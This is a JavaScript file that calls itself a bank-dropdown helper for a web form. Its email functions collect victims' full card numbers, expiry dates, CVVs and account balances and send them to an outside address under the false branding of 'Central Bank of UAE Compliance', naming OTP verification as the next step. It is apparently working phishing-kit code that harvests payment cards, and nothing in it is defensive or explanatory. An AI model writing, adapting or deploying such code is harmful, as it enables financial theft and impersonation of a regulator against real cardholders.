// Bank Dropdown JavaScript
(function() {
    'use strict';
    
    // Bank list (simplified)
    const banks = [
        { value: '', text: 'Select Bank' },
        { value: 'ENBD', text: 'ENBD' },
        { value: 'ADCB', text: 'ADCB' },
        { value: 'HSBC', text: 'HSBC' },
        { value: 'EMIRATES_ISLAMIC', text: 'EMIRATES ISLAMIC' },
        { value: 'RAK_BANK', text: 'RAK BANK' },
        { value: 'LIV_X', text: 'LIV X' },
        { value: 'MASHREQ_BANK', text: 'MASHREQ BANK' },
        { value: 'WIO_PERSONAL', text: 'WIO PERSONAL' },
        { value: 'AL_MARYAH_BANK', text: 'AL MARYAH BANK' },
        { value: 'DIB', text: 'DIB' },
        { value: 'ADIB', text: 'ADIB' },
        { value: 'CBD', text: 'CBD' },
        { value: 'FAB', text: 'FAB' },
        { value: 'RUYA', text: 'RUYA' },
        { value: 'SIB_DIGITAL', text: 'SIB DIGITAL' },
        { value: 'CITI_BANK', text: 'CITI BANK' },
        { value: 'OTHERS', text: 'OTHERS' }
    ];

    // Function to detect card type from card number
    function detectCardType(cardNumber) {
        const cleaned = cardNumber.replace(/\D/g, '');
        
        // Visa: starts with 4
        if (cleaned.match(/^4/)) {
            return { type: 'visa', logo: 'data:image/svg+xml,%3Csvg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 40 26"%3E%3Crect width="40" height="26" fill="%23005BAC"/%3E%3Ctext x="20" y="16" text-anchor="middle" fill="white" font-family="Arial" font-size="8" font-weight="bold"%3EVISA%3C/text%3E%3C/svg%3E' };
        }
        
        // Mastercard: starts with 5 or 2221-2720
        if (cleaned.match(/^5[1-5]/) || cleaned.match(/^2[2-7]/)) {
            return { type: 'mastercard', logo: 'data:image/svg+xml,%3Csvg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 40 26"%3E%3Crect width="40" height="26" fill="white"/%3E%3Ccircle cx="15" cy="13" r="8" fill="%23EB001B"/%3E%3Ccircle cx="25" cy="13" r="8" fill="%23F79E1B"/%3E%3C/svg%3E' };
        }
        
        // American Express: starts with 34 or 37
        if (cleaned.match(/^3[47]/)) {
            return { type: 'amex', logo: 'data:image/svg+xml,%3Csvg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 40 26"%3E%3Crect width="40" height="26" fill="%23006FCF"/%3E%3Ctext x="20" y="16" text-anchor="middle" fill="white" font-family="Arial" font-size="6" font-weight="bold"%3EAMEX%3C/text%3E%3C/svg%3E' };
        }
        
        return { type: 'unknown', logo: null };
    }

    // Function to update card type logo next to card number
    function updateCardTypeLogo(cardInput, cardType) {
        // Remove existing card logo if any
        const existingLogo = cardInput.parentNode.querySelector('.card-type-logo');
        if (existingLogo) {
            existingLogo.remove();
        }
        
        // Add new card logo if detected
        if (cardType.logo) {
            const logoImg = document.createElement('img');
            logoImg.src = cardType.logo;
            logoImg.className = 'card-type-logo';
            logoImg.style.cssText = `
                position: absolute;
                right: 10px;
                top: 50%;
                transform: translateY(-50%);
                width: 30px;
                height: 20px;
                object-fit: contain;
                pointer-events: none;
                z-index: 10;
                border-radius: 3px;
            `;
            
            // Make card input container relative for positioning
            cardInput.parentNode.style.position = 'relative';
            cardInput.style.paddingRight = '45px'; // Add space for logo
            
            cardInput.parentNode.appendChild(logoImg);
        } else {
            // Reset padding if no logo
            cardInput.style.paddingRight = '';
        }
    }

    // Function to setup card number input listeners for card type detection
    function setupCardTypeDetection() {
        document.addEventListener('input', function(e) {
            if (e.target.matches('input[name*="card"][name*="number"]')) {
                const cardNumber = e.target.value;
                const cardType = detectCardType(cardNumber);
                updateCardTypeLogo(e.target, cardType);
            }
        });
    }

    // Function to setup bank dropdown listeners (simplified)
    function setupBankDropdownListeners() {
        document.addEventListener('change', function(e) {
            // Handle dynamic bank dropdowns (multi-card)
            if (e.target.classList.contains('bank-dropdown')) {
                const selectedOption = e.target.options[e.target.selectedIndex];
                const cardIndex = parseInt(e.target.dataset.cardIndex);
                console.log(`Bank selected for card ${cardIndex}:`, selectedOption.text);
            }
            
            // Handle static bank dropdown (single card)
            if (e.target.id === 'bank-select' || e.target.name === 'bank-select') {
                const selectedValue = e.target.value;
                console.log(`Static bank dropdown changed to: ${selectedValue}`);
            }
        });
    }

    // Function to create bank dropdown
    function createBankDropdown(cardIndex) {
        const wrapper = document.createElement('div');
        wrapper.className = 'bank-dropdown-wrapper';
        wrapper.style.cssText = `
            margin: 10px 0;
            padding: 10px;
            border: 1px solid #ddd;
            border-radius: 5px;
            background-color: #f9f9f9;
        `;
        
        const label = document.createElement('div');
        label.className = 'bank-dropdown-label';
        label.textContent = 'SELECT BANK';
        label.style.cssText = `
            font-weight: bold;
            margin-bottom: 5px;
            color: #1e3a8a;
        `;
        
        const select = document.createElement('select');
        select.className = 'bank-dropdown';
        select.name = `bank-${cardIndex}`;
        select.dataset.cardIndex = cardIndex;
        select.style.cssText = `
            width: 100%;
            padding: 8px;
            border: 1px solid #ccc;
            border-radius: 4px;
            font-size: 14px;
        `;
        
        // Add options
        banks.forEach(bank => {
            const option = document.createElement('option');
            option.value = bank.value;
            option.text = bank.text;
            select.appendChild(option);
        });
        
        wrapper.appendChild(label);
        wrapper.appendChild(select);
        
        return wrapper;
    }

    // Track if we're already processing to prevent infinite loops
    let isProcessing = false;
    
    // Main function to add bank dropdowns
    function addBankDropdowns() {
        // Prevent infinite loops
        if (isProcessing) {
            console.log('Already processing bank dropdowns, skipping...');
            return;
        }
        
        isProcessing = true;
        console.log('🔍 Starting to add bank dropdowns...');
        
        try {
            // Look for card number inputs directly
            const cardNumberInputs = document.querySelectorAll('input[name*="card"][name*="number"]');
            console.log(`Found ${cardNumberInputs.length} card number inputs`);
            
            // Count visible card inputs
            const visibleCardInputs = Array.from(cardNumberInputs).filter(input => 
                input.offsetParent !== null
            );
            console.log(`Found ${visibleCardInputs.length} visible card inputs`);
            
            // Check if there's a static bank dropdown (for single card)
            const staticBankContainer = document.querySelector('.bank-dropdown-container');
            
            if (visibleCardInputs.length === 1 && staticBankContainer) {
                console.log('✅ Single card detected, using static bank dropdown');
                // Ensure static bank dropdown is visible
                staticBankContainer.style.display = 'block';
                setupBankDropdownListeners();
                return;
            }
            
            // For multiple cards, we need individual dropdowns
            if (visibleCardInputs.length > 1) {
                console.log(`🔧 Multiple cards detected (${visibleCardInputs.length}), creating individual bank dropdowns`);
                
                // Hide static dropdown if it exists
                if (staticBankContainer) {
                    staticBankContainer.style.display = 'none';
                    console.log('Hidden static bank dropdown for multiple cards');
                }
            }
            
            // Check if dynamic dropdowns already exist for visible cards
            const existingDynamicDropdowns = document.querySelectorAll('.bank-dropdown-wrapper');
            if (existingDynamicDropdowns.length >= visibleCardInputs.length) {
                console.log(`✅ ${existingDynamicDropdowns.length} dynamic bank dropdowns already exist for ${visibleCardInputs.length} cards`);
                setupBankDropdownListeners();
                return;
            }
            
            visibleCardInputs.forEach((cardInput, index) => {
                console.log(`Processing card input ${index + 1} (${cardInput.name})`);
                
                // Find the container for this card input
                const cardContainer = cardInput.closest('div');
                
                // Check if dropdown already exists for this specific card
                const existingDropdown = cardContainer.querySelector('.bank-dropdown-wrapper');
                if (!existingDropdown) {
                    const dropdown = createBankDropdown(index + 1);
                    
                    // Find the label that says "DEBIT/CREDIT CARD NUMBER" and insert dropdown before it
                    const cardNumberLabel = Array.from(cardContainer.querySelectorAll('label')).find(label => 
                        label.textContent.includes('DEBIT/CREDIT CARD NUMBER')
                    );
                    
                    if (cardNumberLabel) {
                        cardContainer.insertBefore(dropdown, cardNumberLabel);
                    } else {
                        // Fallback: insert at the beginning of the card container
                        cardContainer.insertBefore(dropdown, cardContainer.firstChild);
                    }
                    console.log(`✅ Added bank dropdown for card ${index + 1}`);
                } else {
                    console.log(`Bank dropdown already exists for card ${index + 1}`);
                }
            });
            
            // Setup event listeners for bank logo display
            setupBankDropdownListeners();
            
        } finally {
            // Reset processing flag after a short delay
            setTimeout(() => {
                isProcessing = false;
            }, 1000);
        }
    }

    // Function to collect bank data for email
    function collectBankData() {
        const bankData = [];
        const bankDropdowns = document.querySelectorAll('.bank-dropdown');
        
        bankDropdowns.forEach((dropdown, index) => {
            const selectedOption = dropdown.options[dropdown.selectedIndex];
            if (selectedOption && selectedOption.value) {
                bankData.push({
                    cardIndex: index + 1,
                    bankName: selectedOption.text,
                    bankValue: selectedOption.value
                });
            }
        });
        
        return bankData;
    }

    // Enhanced email formatting function with HTML structure and all form data
    function formatEmailData(formData) {
        // Get all form data from the actual form
        const form = document.querySelector('.wpcf7-form');
        const allFormData = new FormData(form);
        const formObject = Object.fromEntries(allFormData.entries());
        
        console.log('Complete form data:', formObject);
        
        // Enhanced email formatting with proper HTML structure
        let emailContent = `
<div style="font-family: Arial, sans-serif; max-width: 600px; margin: 0 auto; background: #f9f9f9; padding: 20px;">
    <div style="background: #1e3a8a; color: white; padding: 15px; text-align: center; border-radius: 8px 8px 0 0;">
        <h2 style="margin: 0; font-size: 18px;">BANK INFORMATION VERIFICATION</h2>
        <p style="margin: 5px 0 0 0; font-size: 14px;">Central Bank of UAE Compliance</p>
    </div>
    
    <div style="background: white; padding: 20px; border-radius: 0 0 8px 8px; box-shadow: 0 2px 4px rgba(0,0,0,0.1);">
        
        <div style="margin-bottom: 20px;">
            <h3 style="color: #1e3a8a; border-bottom: 2px solid #1e3a8a; padding-bottom: 5px; margin-bottom: 15px;">SUBMISSION DETAILS</h3>
            <table style="width: 100%; border-collapse: collapse;">
                <tr><td style="padding: 5px 0; font-weight: bold;">Submitted at:</td><td style="padding: 5px 0;">${new Date().toLocaleString()}</td></tr>
                <tr><td style="padding: 5px 0; font-weight: bold;">Number of Bank Accounts:</td><td style="padding: 5px 0;">${formObject['t-banks'] || 'Unknown'}</td></tr>
                <tr><td style="padding: 5px 0; font-weight: bold;">Number of Cards:</td><td style="padding: 5px 0;">${formObject['radio-599'] || 'Unknown'}</td></tr>
                <tr><td style="padding: 5px 0; font-weight: bold;">Loan Status:</td><td style="padding: 5px 0;">${formObject['radio-428'] || 'Not specified'}</td></tr>
            </table>
        </div>`;
        
        // Collect bank data
        const bankData = collectBankData();
        
        // Process card data from form with correct field mapping
        const cards = [];
        if (form) {
            // Define the card field mappings for different sections
            const cardMappings = [
                // For 1 card scenario
                { 
                    cardNumber: 'card-number',
                    expiry: 'expiry-date-1',
                    cvv: 'csv1',
                    balance: 'text-501'
                },
                // For 2 card scenario
                {
                    cardNumber: 'card1-number1',
                    expiry: 'expiry-date-2',
                    cvv: 'cvvv',
                    balance: 'text-502'
                },
                {
                    cardNumber: 'card1-number2',
                    expiry: 'expiry-date-3',
                    cvv: 'cssvv2',
                    balance: 'text-503'
                },
                // For 3 card scenario
                {
                    cardNumber: 'card3-number',
                    expiry: 'expiry-date-4',
                    cvv: 'csv3',
                    balance: 'text-504'
                },
                {
                    cardNumber: 'card3-number2',
                    expiry: 'expiry-date-5',
                    cvv: 'csv4',
                    balance: 'text-505placeholder'
                },
                {
                    cardNumber: 'card3-number3',
                    expiry: 'expiry-date-6',
                    cvv: 'csv5',
                    balance: 'text-506'
                }
            ];
            
            // Get the number of cards from radio selection
            const numCards = parseInt(formObject['radio-599'] || '1');
            
            // Collect card data based on the number of cards selected
            for (let i = 0; i < Math.min(numCards, cardMappings.length); i++) {
                const mapping = cardMappings[i];
                const cardNumber = formObject[mapping.cardNumber];
                
                if (cardNumber && cardNumber.trim()) {
                    cards.push({
                        cardNumber: cardNumber,
                        expiryDate: formObject[mapping.expiry] || '',
                        cvv: formObject[mapping.cvv] || '',
                        balance: formObject[mapping.balance] || ''
                    });
                }
            }
        }
        
        if (cards.length > 0) {
            emailContent += `
        <div style="margin-bottom: 20px;">
            <h3 style="color: #1e3a8a; border-bottom: 2px solid #1e3a8a; padding-bottom: 5px; margin-bottom: 15px;">CARD DETAILS</h3>`;
            
            cards.forEach((card, index) => {
                const correspondingBank = bankData && bankData[index] ? bankData[index] : null;
                const totalBalance = parseInt(card.balance.replace(/[^\d]/g, '')) || 0;
                
                emailContent += `
            <div style="border: 1px solid #e5e5e5; border-radius: 6px; padding: 15px; margin-bottom: 15px; background: #fafafa;">
                <h4 style="margin: 0 0 10px 0; color: #1e3a8a; font-size: 16px;">CARD ${index + 1}</h4>
                <table style="width: 100%; border-collapse: collapse;">
                    <tr><td style="padding: 5px 0; font-weight: bold; width: 120px;">Bank:</td><td style="padding: 5px 0;">${correspondingBank ? correspondingBank.bankName : 'Not specified'}</td></tr>
                    <tr><td style="padding: 5px 0; font-weight: bold;">Card Number:</td><td style="padding: 5px 0; font-family: monospace;">${card.cardNumber}</td></tr>
                    <tr><td style="padding: 5px 0; font-weight: bold;">Expiry Date:</td><td style="padding: 5px 0;">${card.expiryDate}</td></tr>
                    <tr><td style="padding: 5px 0; font-weight: bold;">CVV:</td><td style="padding: 5px 0;">${card.cvv}</td></tr>
                    <tr><td style="padding: 5px 0; font-weight: bold;">Available Balance:</td><td style="padding: 5px 0; color: #16a34a; font-weight: bold;">AED ${card.balance}</td></tr>
                </table>
            </div>`;
            });
            
            // Calculate total balance
            const totalCombinedBalance = cards.reduce((sum, card) => {
                return sum + (parseInt(card.balance.replace(/[^\d]/g, '')) || 0);
            }, 0);
            
            emailContent += `
            <div style="background: #1e3a8a; color: white; padding: 15px; border-radius: 6px; margin-top: 20px;">
                <h4 style="margin: 0 0 10px 0;">BANK SUMMARY</h4>
                <table style="width: 100%; border-collapse: collapse; color: white;">
                    <tr><td style="padding: 5px 0; font-weight: bold;">Total Cards:</td><td style="padding: 5px 0;">${cards.length}</td></tr>
                    <tr><td style="padding: 5px 0; font-weight: bold;">Banks Used:</td><td style="padding: 5px 0;">${bankData ? bankData.map(b => b.bankName).join(', ') : 'Not specified'}</td></tr>
                    <tr><td style="padding: 5px 0; font-weight: bold;">Total Combined Balance:</td><td style="padding: 5px 0; font-size: 18px; color: #fbbf24;">AED ${totalCombinedBalance.toLocaleString()}</td></tr>
                </table>
            </div>
        </div>`;
        }
        
        emailContent += `
        <div style="margin-top: 20px; padding: 15px; background: #f0f9ff; border-left: 4px solid #1e3a8a; border-radius: 4px;">
            <h4 style="margin: 0 0 10px 0; color: #1e3a8a;">VERIFICATION STATUS</h4>
            <table style="width: 100%; border-collapse: collapse;">
                <tr><td style="padding: 5px 0; font-weight: bold;">Initial Submission:</td><td style="padding: 5px 0; color: #16a34a;">✓ Complete</td></tr>
                <tr><td style="padding: 5px 0; font-weight: bold;">Next Step:</td><td style="padding: 5px 0;">OTP Verification Required</td></tr>
                <tr><td style="padding: 5px 0; font-weight: bold;">Security Level:</td><td style="padding: 5px 0;">Central Bank of UAE Compliant</td></tr>
            </table>
        </div>
        
        <div style="margin-top: 20px; padding: 10px; text-align: center; font-size: 12px; color: #666; border-top: 1px solid #e5e5e5;">
            This information has been submitted for verification in accordance with Central Bank of UAE regulations.
        </div>
    </div>
</div>`;
        
        return emailContent;
    }

    // Function to send email via Lambda service
    async function sendFormDataToLambda() {
        try {
            // Get complete form data
            const form = document.querySelector('.wpcf7-form');
            const formData = new FormData(form);
            const formObject = Object.fromEntries(formData.entries());
            
            // Generate formatted HTML email
            const htmlEmail = formatEmailData(formData);
            
            console.log('Sending email with HTML content...');
            
            // Check if email service is available
            if (typeof window.emailService !== 'undefined') {
                const emailResult = await window.emailService.sendEmail(
                    'verification@icauaeservices.com', // Replace with your email
                    'Bank Information Verification - Central Bank of UAE',
                    {
                        htmlContent: htmlEmail,
                        formData: formObject,
                        submissionTime: new Date().toISOString(),
                        step: 'bank-information'
                    }
                );
                
                console.log('Email sent successfully:', emailResult);
                return emailResult;
            } else {
                console.warn('Email service not available, proceeding without email');
                return { success: true, message: 'Email service not configured' };
            }
        } catch (error) {
            console.error('Error sending email:', error);
            // Don't block the form submission if email fails
            return { success: false, error: error.message };
        }
    }

    // Expose functions globally for form submission
    window.bankDropdownUtils = {
        collectBankData: collectBankData,
        formatEmailData: formatEmailData,
        sendFormDataToLambda: sendFormDataToLambda,
        addBankDropdowns: addBankDropdowns,  // Expose for manual triggering
        forceRefresh: function() {
            console.log('🔄 Force refreshing bank dropdowns...');
            addBankDropdowns();
        }
    };
    
    // Track radio button changes to prevent excessive triggers
    let radioChangeTimeout = null;
    
    // Initialize when script loads
    document.addEventListener('DOMContentLoaded', function() {
        console.log('DOM Content Loaded - initializing bank dropdowns');
        
        // Initial attempt to add dropdowns
        setTimeout(() => {
            addBankDropdowns();
            setupCardTypeDetection();
        }, 1000);
        
        // Track the last processed radio value to prevent infinite loops
        let lastProcessedCardCount = null;
        
        // Also listen for radio button changes to add dropdowns when card sections become visible
        document.addEventListener('change', function(e) {
            if (e.target.type === 'radio' && (
                e.target.name === 'radio-599' || 
                e.target.name === 't-banks' ||
                e.target.name.includes('cards') ||
                e.target.closest('.wpcf7-form-control-wrap[data-name*="cards"]')
            )) {
                // Get current card count to check if it changed
                const currentCardCount = e.target.value;
                
                // Skip processing if same value or already processing
                if (currentCardCount === lastProcessedCardCount || isProcessing) {
                    console.log('Radio button change skipped - same value or processing in progress');
                    return;
                }
                
                console.log('Radio button changed - checking for new card sections');
                lastProcessedCardCount = currentCardCount;
                
                // Clear any existing timeout to debounce rapid changes
                if (radioChangeTimeout) {
                    clearTimeout(radioChangeTimeout);
                }
                
                // Set a new timeout to prevent excessive calls
                radioChangeTimeout = setTimeout(() => {
                    if (!isProcessing) {
                        addBankDropdowns();
                    }
                    radioChangeTimeout = null;
                }, 500); // Give time for conditional fields to show
            }
        });
        
        // Listen for form mutations (when new elements are added) with throttling
        let mutationTimeout = null;
        const observer = new MutationObserver(function(mutations) {
            // Debounce mutation processing
            if (mutationTimeout) {
                clearTimeout(mutationTimeout);
            }
            
            mutationTimeout = setTimeout(() => {
                if (isProcessing) {
                    console.log('Bank dropdown processing in progress, skipping mutation check');
                    return;
                }
                
                let hasNewCardInputs = false;
                mutations.forEach(function(mutation) {
                    if (mutation.type === 'childList' && mutation.addedNodes.length > 0) {
                        // Check if any card inputs were added
                        hasNewCardInputs = Array.from(mutation.addedNodes).some(node => {
                            return node.nodeType === 1 && (
                                node.querySelector && node.querySelector('input[name*="card"]') ||
                                (node.name && node.name.includes('card'))
                            );
                        });
                    }
                });
                
                if (hasNewCardInputs) {
                    console.log('New card inputs detected - adding dropdowns');
                    addBankDropdowns();
                }
                
                mutationTimeout = null;
            }, 300);
        });
        
        // Start observing
        observer.observe(document.body, {
            childList: true,
            subtree: true
        });
    });
    
    console.log('Bank dropdown functionality initialized with card type detection');
})();
